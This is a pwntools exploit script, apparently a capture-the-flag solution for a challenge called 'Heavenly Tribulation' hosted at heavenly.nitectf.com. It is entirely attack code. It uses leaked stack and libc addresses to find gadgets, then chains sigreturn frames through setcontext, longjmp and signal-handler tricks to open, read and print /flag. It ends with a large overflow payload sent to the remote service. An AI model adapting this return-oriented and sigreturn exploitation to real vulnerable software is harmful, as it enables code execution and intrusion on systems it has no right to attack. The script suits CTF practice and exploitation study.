from pwn import *

context.arch = 'amd64'
context.binary = elf = ELF("./azureheavenSect")
libc = ELF("/home/shon/nitectf/Heavenly_Tribulation/libc.so.6")
context.log_level = "info"
io = remote("heavenly.nitectf.com", 1337)

print(io.recvuntil(b"!"))
_ = io.recvline()
prompt = io.recvline()

_, buffer_leak, read_leak = prompt.split(b" ")
buf = int(buffer_leak, 16)
read_leak = int(read_leak, 16)

libc.address = read_leak - libc.sym['read']
restorer = next(libc.search(asm('mov rax, 15; syscall'), executable=True))

log.info(f"buffer = {hex(buf)}")
log.info(f"libc base = {hex(libc.address)}")

flag_str = buf
out_buf  = buf + 0xf000

ret_gadget      = libc.address + 0x13bbf3
pop_rax_jmp_rcx = libc.address + 0x17541a
syscall_site    = libc.address + 0xf5ba9
longjmp_cancel  = libc.address + 0x45178
unwind_stop     = libc.address + 0xa5760
unwind_stop_ret = libc.address + 0xa576e
setcontext_tail = libc.sym.setcontext + 0xec

# frame 0: openat(AT_FDCWD, "/flag", 0)
f0 = SigreturnFrame()
f0.rdi = -100 & 0xffffffffffffffff
f0.rsi = flag_str
f0.rdx = 0
f0.r12 = buf + 0x420
f0.rsp = buf + 0x2000
f0.rcx = syscall_site
f0.rip = pop_rax_jmp_rcx
f0.csgsfs = 0x33 | (0x2b << 48)

# frame 1: read(3, out_buf, 0x100)
f1 = SigreturnFrame()
f1.rdi = 3
f1.rsi = out_buf
f1.rdx = 0x100
f1.r12 = buf + 0x440
f1.rsp = buf + 0x3000
f1.rcx = syscall_site
f1.rip = pop_rax_jmp_rcx
f1.csgsfs = 0x33 | (0x2b << 48)

# frame 2: write(1, out_buf, 0x100)
f2 = SigreturnFrame()
f2.rdi = 1
f2.rsi = out_buf
f2.rdx = 0x100
f2.r12 = buf + 0x460
f2.rsp = buf + 0x4000
f2.rcx = syscall_site
f2.rip = pop_rax_jmp_rcx
f2.csgsfs = 0x33 | (0x2b << 48)

# frame 3: exit_group(0)
f3 = SigreturnFrame()
f3.rdi = 0
f3.rsp = buf + 0x5000
f3.rcx = syscall_site
f3.rip = pop_rax_jmp_rcx
f3.csgsfs = 0x33 | (0x2b << 48)

f1_bytes = p64(unwind_stop_ret) + bytes(f1)[8:]
f2_bytes = p64(unwind_stop_ret) + bytes(f2)[8:]
f3_bytes = p64(unwind_stop_ret) + bytes(f3)[8:]

chain  = b"/flag\0"
chain += b"\0" * (0x028 - len(chain)) + p64(buf + 0x1008)   # r8
chain += b"\0" * (0x030 - len(chain)) + p64(buf + 0x10010)  # r9
chain += b"\0" * (0x068 - len(chain)) + p64(buf + 0x300)    # rdi -> jmpbuf
chain += b"\0" * (0x070 - len(chain)) + p64(ret_gadget)     # rsi -> SIGSEGV handler
chain += b"\0" * (0x088 - len(chain)) + p64(unwind_stop)    # rdx -> jmp target
chain += b"\0" * (0x098 - len(chain)) + p64(0)              # rcx
chain += b"\0" * (0x0a8 - len(chain)) + p64(longjmp_cancel) # r10 -> jmp target

chain += b"\0" * (0x300 - len(chain)) + p64(0)              # rbx  @ 0x300
chain += b"\0" * (0x310 - len(chain)) + p64(buf + 0x400)    # r12  @ 0x310 (first node)
chain += p64(0)                                              # r13  @ 0x318
chain += p64(0)                                              # r14  @ 0x320
chain += p64(0)                                              # r15

chain += b"\0" * (0x400 - len(chain))
chain += p64(libc.sym.signal) + p64(11) + p64(0) + p64(buf + 0x420)
chain += p64(restorer) + p64(0) + p64(0) + p64(buf + 0x440)
chain += p64(restorer) + p64(0) + p64(0) + p64(buf + 0x460)
chain += p64(restorer) + p64(0) + p64(0) + p64(buf + 0x480)   # -> write
chain += p64(restorer) + p64(0) + p64(0) + p64(0)              # launder for write's frame

chain += b"\0" * (0x1000 - len(chain)) + bytes(f0)
chain += b"\0" * (0x2000 - len(chain)) + p64(constants.SYS_openat) + f1_bytes
chain += b"\0" * (0x3000 - len(chain)) + p64(constants.SYS_read)   + f2_bytes
chain += b"\0" * (0x4000 - len(chain)) + p64(constants.SYS_write)  + f3_bytes
chain += b"\0" * (0x5000 - len(chain)) + p64(constants.SYS_exit_group)

payload  = chain
payload += b'A' * (0x10000 - len(payload))
payload += p64(setcontext_tail)
payload += b'A' * (0x10018 - len(payload))
assert len(payload) == 0x10018

io.send(payload)
io.interactive()